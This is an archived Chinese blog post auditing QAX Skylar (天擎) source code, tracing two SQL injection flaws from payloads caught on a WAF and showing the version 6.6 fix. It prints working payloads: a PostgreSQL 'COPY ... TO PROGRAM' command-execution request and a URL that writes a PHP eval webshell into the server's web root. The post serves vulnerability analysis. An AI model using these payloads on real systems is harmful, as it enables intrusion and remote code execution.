---
title: 天擎部分漏洞
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/a062.html
published_at: '2021-04-27'
archived_at: '2026-12-29'
category: 05-code-audit
tags:
- 代码审计
- 日常
summary: '在某大型活动中捕获到了天擎（QAX Skylar）的几个0day，跟代码审了下 0x01 第一类活动期间在WAF上拦截到一枚注入，数据包如下 POST /api/upload_client_conf.json?mid=马赛克
  HTTP/1.1Host: 马赛克User-Agent: Mozilla/5.0 (Windo...'
license: 版权归原作者所有
content_hash: sha256:4ede6805353595c13dd90cc9b31216566f7b641328211b323928129afe165f4c
---

> **原文标题**：天擎部分漏洞
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/a062.html>
> **发布日期**：2021-04-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

在某大型活动中捕获到了天擎（QAX Skylar）的几个0day，跟代码审了下

# 0x01 第一类

活动期间在`WAF`上拦截到一枚注入，数据包如下

```
POST /api/upload_client_conf.json?mid=马赛克 HTTP/1.1
Host: 马赛克
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.88 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Length: 128
Content-Type: application/json

{"summary": {"0": {"nickname": "cpu='1';CopY(sElEct 1)TO pRogRAM 'echo 1 > ..\\www\\res\\style\\test.css';--", "value": "1"}}}
```

短短几行数据包内容，判断出是天擎的某个接口存在注入，打开之前获取到的源码进行追踪

## API_URL

注意到`POST`请求的`URI`是`/api/upload_client_conf.json`，源代码里全局搜了下，发现在`application/task/cron/NgxMsgConsumeCommand.php`定义了一些`json`数据接口

![image-20210427170759322](./images/01.webp)

```php
class NgxMsgConsumeCommand extends AbstractConsumerCommand
{
    public $has_gongan_right = false;
    public $defaultAction = "cron";
    const MSG_CHANNEL_TASK_STATUS = "task_status";
    const MSG_CHANNEL_CLIENT_REG = "client_reg";
    const MSG_CHANNEL_CLIENT_UNINSTALL = "client_uninst";
    const MSG_CHANNEL_CLIENT_NEW_CLIENT = "new_client";
    const MSG_CHANNEL_CLIENT_MID_RESET = "mid_reset";
    const MSG_CHANNEL_EVENT_CLIENT_LOG = "upload_client_log";
    const MSG_CHANNEL_CLIENT_CONF = "upload_client_conf";
    const MSG_CHANNEL_UPDATE_IMPORT = "update_import_time";
    const MSG_CHANNEL_UPGRADE_LOG2REPORT = "upgrade_log2report";
    const MSG_CHANNEL_SERVER_UPGRADE = "server_upgrade";
    const MSG_CHANNEL_LEAK_DOWNLOAD_STATUS = "update_leak_download_status";
    const MSG_CHANNEL_INSERT_LEAK_INFO = "insert_leak_info";
    const SH_MDM_SERVICE = "senha_mdm_service";
    const MSG_CHANNEL_ALARM_PUSH = "alarm_push";
    const CLIENT_LOG_TYPE_LEAK_REPAIR = "leak_repair";
    const CLIENT_LOG_TYPE_LEAK_REPAIR_ALL = "leak_repair_all";
    const CLIENT_LOG_TYPE_AUDIT = "audit";
    const CLIENT_LOG_TYPE_CLIENT_UPGRADE = "update_log";
    const CLIENT_LOG_TYPE_CLIENT_EXT_INFO = "client_ext_info";
    const CLIENT_LOG_TYPE_REGISTRY = "registry";
    const CLIENT_LOG_TYPE_COREMAIL_LINK = "coremail_link";
    const CLIENT_LOG_TYPE_AGENT_ST = "st@at";
    const CLIENT_LOG_TYPE_AGENT_HM = "hm@at";
    const CLIENT_LOG_POLICY_VERSION = "policy_version";
```

在该类中将`upload_client_conf`赋值给`MSG_CHANNEL_CLIENT_CONF`并在同类中的`doConsumeMsg`方法引用

```php
public function doConsumeMsg($mq_msg, $msg)
    {
        $msg_channel = $msg["channel"];
        $msg_data = $msg["data"];
        $msg_mid = isset($msg["mid"]) ? $msg["mid"] : "";
        $will_ack_msg = false;
        switch ($msg_channel) {
            /*...................省略代码*/
            case NgxMsgConsumeCommand::MSG_CHANNEL_CLIENT_CONF:
                ObjectFinder::find("ClientLogic")->updateClientConfFromMsg($msg_mid, $msg_data);
                break;
            case NgxMsgConsumeCommand::MSG_CHANNEL_SERVER_UPGRADE:
                ObjectFinder::find("EventLogLogic")->captureServerUpgrade($msg_data);
                break;
            case NgxMsgConsumeCommand::MSG_CHANNEL_ALARM_PUSH:
                ObjectFinder::find("AlarmLogic")->dealAlarmMsg($msg_data);
                break;
            default:
                break;
        }
        return $will_ack_msg;
    }
```

其中使用`ObjectFinder::find("ClientLogic")->updateClientConfFromMsg($msg_mid, $msg_data);`动态加载`ClientLogic`类中的方法`updateClientConfFromMsg`，全局搜下看看，发现不是要找的方法

![image-20210427171635993](./images/02.webp)

那么全局搜下`MSG_CHANNEL_CLIENT_CONF`看看哪里引用了这个常量，

![image-20210427171802142](./images/03.webp)

找到符合打过来的`payload`的类`AssetNgxMsgConsumer`，对应文件`ext/asset/www/source/domain/sub_consumer/AssetNgxMsgConsumer.php`，`AssetNgxMsgConsumer`类继承了`PluginNgxMsgSubConsumer`抽象类，`PluginNgxMsgSubConsumer`类使用了`PluginSubConsumer`接口返回消费者类`NgxMsgConsumeCommand`

```php
//AssetNgxMsgConsumer.php
class AssetNgxMsgConsumer extends PluginNgxMsgSubConsumer
{
    public function doConsume($mq_msg, $msg)
    {
        $msg_channel = $msg["channel"];
        $msg_data = $msg["data"];
        $mid = isset($msg["mid"]) ? $msg["mid"] : "";
        switch ($msg_channel) {
            case NgxMsgConsumeCommand::MSG_CHANNEL_CLIENT_CONF:
                foreach ($msg_data as $key => $value) {
                    switch ($key) {
                        /*省略代码*/
                        case "summary":
                            ObjectFinder::find("SummaryLogic")->updateSummaryForAssetRegister($mid, $value);
                            break;
                    }
                }
        }
    }
}

//PluginNgxMsgSubConsumer.php
abstract class PluginNgxMsgSubConsumer implements PluginSubConsumer
{
    public function getConsumerClass()
    {
        return "NgxMsgConsumeCommand";
    }
    public function consume()
    {
        $args = func_get_args();
        list($mq_msg, $msg) = $args;
        return $this->doConsume($mq_msg, $msg);
    }
    public abstract function doConsume($mq_msg, $msq);
}
//PluginSubConsumer.php
interface PluginSubConsumer
{
    /**
     * @return mixed
     */
    public function getConsumerClass();
    /**
     * @return bool  是否处理成功
     */
    public function consume();
}
```

在`AssetNgxMsgConsumer`中动态加载`SummaryLogic`类，对应文件`ext/asset/www/source/logic/SummaryLogic.php`中的方法`updateSummaryForAssetRegister`，跟进去看下

```php
class SummaryLogic
{
    private $_minide_cli = NULL;
    private $_summary_dao = NULL;
    private $_hardware_dao = NULL;
    private $_software_dao = NULL;
    protected $_software_lib_table = "client_software_lib";
    const NAC_ASSETS_TO_RDS = "nac_assets_to_rds";
    const NAC_ASSETS_TUBE = "work_queue_nac_portal802config";
    const ASSET_NOTIFY_IOT = "asset_notify_iot";
    const NAC_ASSETS_MAX_COUNT = 10000;
    const CODE_INVALID_PARAM_FORMAT = 500;
    public function __construct()
    {
        $this->_summary_dao = ObjectFinder::find("SummaryDao"); //加载SummaryDao工具类
        $this->_hardware_dao = ObjectFinder::find("HardwareDao");
        $this->_software_dao = ObjectFinder::find("SoftwareDao");
        $this->_network_dao = ObjectFinder::find("NetworkDao");
        $this->_minide_cli = new Skyminide\Skylarminide();
        $this->_type_map = $this->_summary_dao->getVisibleAssetRegisterTypeColumn();
        $this->_type_map = json_decode($this->_type_map["item"], 1);
    }
/*....*/
        public function updateSummaryForAssetRegister($mid, $mes_data)
    {
        $summary = array();
        foreach ($mes_data as $data) {
            $summary[$data["nickname"]] = $data["value"];
        }
        $gid = "";
        if (isset($summary["group"])) {
            $gid = $summary["group"];
            unset($summary["group"]);
        }
        if (isset($summary["device_use"]) && !empty($summary["device_use"])) {
            $device_uses = $this->_summary_dao->getDeviceUseByName($summary["device_use"]);
            $device_use_id = NULL;
            if (empty($device_uses)) {
                $all_device_uses = $this->_summary_dao->getDeviceUse();
                if (!empty($all_device_uses)) {
                    $device_uses["id"] = $all_device_uses[0]["id"];
                }
                Yii::log("upload deleted summray_device_use", CLogger::LEVEL_ERROR, "the  client " . $mid . " upload the nonfound device_use, the upload device_use is: " . $summary["device_use"] . " and we use the default device_use " . $all_device_uses[0]["name"]);
            }
            $summary["device_use"] = $device_uses["id"];
        }
        $detail = $this->_summary_dao->getSummaryDetail($mid);
        if (empty($detail["status"]) || (int) $mes_data["upload_type"] == 1) {
            $this->_summary_dao->updateSummaryForAssetRegister($mid, $summary);//<-漏洞点
        } else {
            Yii::log("mid= " . $mid . " update summary pass", CLogger::LEVEL_INFO, "SummaryLogic");
        }
/*.................*/
    }
```

其中调用了`SummaryDao`类中的`updateSummaryForAssetRegister`方法，相关代码如下

```php
class SummaryDao extends BaseDao
{
    protected $_client_os = "client_os";
    protected $_client_software = "client_software";
    protected $_client = "client";
    protected $_client_hardware_summary = "client_hardware_summary";
    protected $_client_account = "client_account";
    protected $_client_ext = "client_ext";
    protected $_client_group = "client_group";
    protected $_vendor_logo = "vendor_logo";
    protected $_tag_info = "tag_info";
    protected $_client_hd_mainboard = "client_hardware_mainboard";
    protected $_client_device_use = "client_device_use";
    protected $_nac_session_record = "nac_session_record";
    protected $_nac_user = "nac_user";
    protected $_offline_time = Constants::OFFLINE_TIME_SECONDS;
    /*......*/
        public function updateSummaryForAssetRegister($mid, array $summary)
    {
        $bind_vals = array(":mid" => $mid);
        $sql_set = " ";
        foreach ($summary as $key => $value) {
            if (!empty($value)) {
                $bind_vals[":" . $key] = $value;
                $sql_set = $sql_set . $key . " = :" . $key . ", ";
            }
        }
        $sql_set = $sql_set . " is_default = 0 ";
        $sql = sprintf("insert into %s (mid) select :mid  where not exists (select 1 from %s where mid = :mid) limit 1;UPDATE %s SET " . $sql_set . "\r\n\t\t   WHERE mid = :mid", $this->_client_hardware_summary, $this->_client_hardware_summary, $this->_client_hardware_summary);
        $this->exeNoQuery($sql, $bind_vals);
    }
```

可以看出参数`$sql_set`没有经过任何处理直接带入`UPDATE`语句执行导致SQL注入，天擎使用的`PostgreSQL`数据库，`PG`数据库支持文件读写操作，相关函数`COPY...TO...`操作

## 其他多处

根据第一处的关键字`$sql_set`，全局查找了下，发现多处

![image-20210427173715295](./images/04.webp)

### `ext/report/www/source/dao/DataPortalSummaryDao.php`中的`updateSummaryDetail`方法

![image-20210427173755744](./images/05.webp)

### `updateSummaryForAssetRegister`方法

![image-20210427173918895](./images/06.webp)

### `ext/asset/www/source/dao/SummaryDao.php`中的`updateSummaryDetail`方法

![image-20210427174023042](./images/07.webp)

### `updateSummaryForAssetRegister`方法

![image-20210427174107613](./images/08.webp)

### `updateSummaryDetailByNacUser`方法

![image-20210427174136803](./images/09.webp)

# 第二类

第二类`payload`

```
https://192.168.24.196:8443/api/dp/rptsvcsyncpoint?ccid=1';create table O(TEXT);insert into O(T) values('<?php @eval($_POST[1]);?>');copy O(T) to 'C:\Program Files (x86)\360\skylar6\www\1.php';drop table O;--
```

第二类是标准接口，在`data/adminlog_path_dict.json`json文件中存有相关接口名称和`URI`，其中就有该`payload`的`URI`

![image-20210427174452532](./images/10.webp)

天擎使用的`Yii V1`进行的开发，根据`Yii`[官方手册](https://www.yiiframework.com/doc/guide/1.1/zh-cn/basics.controller)，找到了路由对应的控制器`DpController.php`中的`actionRptsvcSyncPoint`方法

Windows路径`application/api/controllers/DpController.php`

Linux路径`ext/cascade/www/application/api/controllers/DpController.php`

```php
public function actionRptsvcSyncPoint()
    {
        $result = Constants::$WEB_SUCCESS_RT;
        try {
            $cc_id = $this->getParam("ccid");
            BizResult::ensureNotFalse(Guid::Valid($cc_id), Constants::WEB_ERROR_PARAM);
            $dp_dao = ObjectFinder::find("DataPortalDao");
            $antiadwa = $dp_dao->getSyncPoint("antiadwa", $cc_id);
            /*.........*/
        $this->renderJson($result);
    }
```

`actionRptsvcSyncPoint`方法获取了传入的`cc_id`并赋值给`$cc_id`，然后调用了`$dp_dao = ObjectFinder::find("DataPortalDao");`动态实例化了`DataPortalDao`类并调用了`getSyncPoint`方法，`getSyncPoint`方法原型（6.3版本）

```php
public function getSyncPoint($biz = NULL, $ccid = NULL)
{
    $rows = NULL;
    try {
        $sql = sprintf("SELECT syncpoint AS count FROM rptsvc_syncpoint WHERE biz = '%s' AND ccid = '%s';", $biz, $ccid);
        $rows = $this->queryRow($sql);
    } catch (Exception $e) {
        $rows["count"] = 0;
    }
    if (is_null($rows["count"])) {
        $rows["count"] = 0;
    }
    return $rows;
}
```

而在6.6版本中，进行了参数绑定

```php
public function getSyncPoint($biz = NULL, $ccid = NULL)
{
    $rows = NULL;
    try {
        $sql = "SELECT syncpoint AS count FROM rptsvc_syncpoint WHERE biz = :biz AND ccid = :ccid;";
        $rows = $this->queryRow($sql, array(":biz" => $biz, ":ccid" => $ccid));
    } catch (Exception $e) {
        $rows["count"] = 0;
    }
    if (is_null($rows["count"])) {
        $rows["count"] = 0;
    }
    return $rows;
}
```

6.3版本直接将`ccid`带入查询，导致了注入
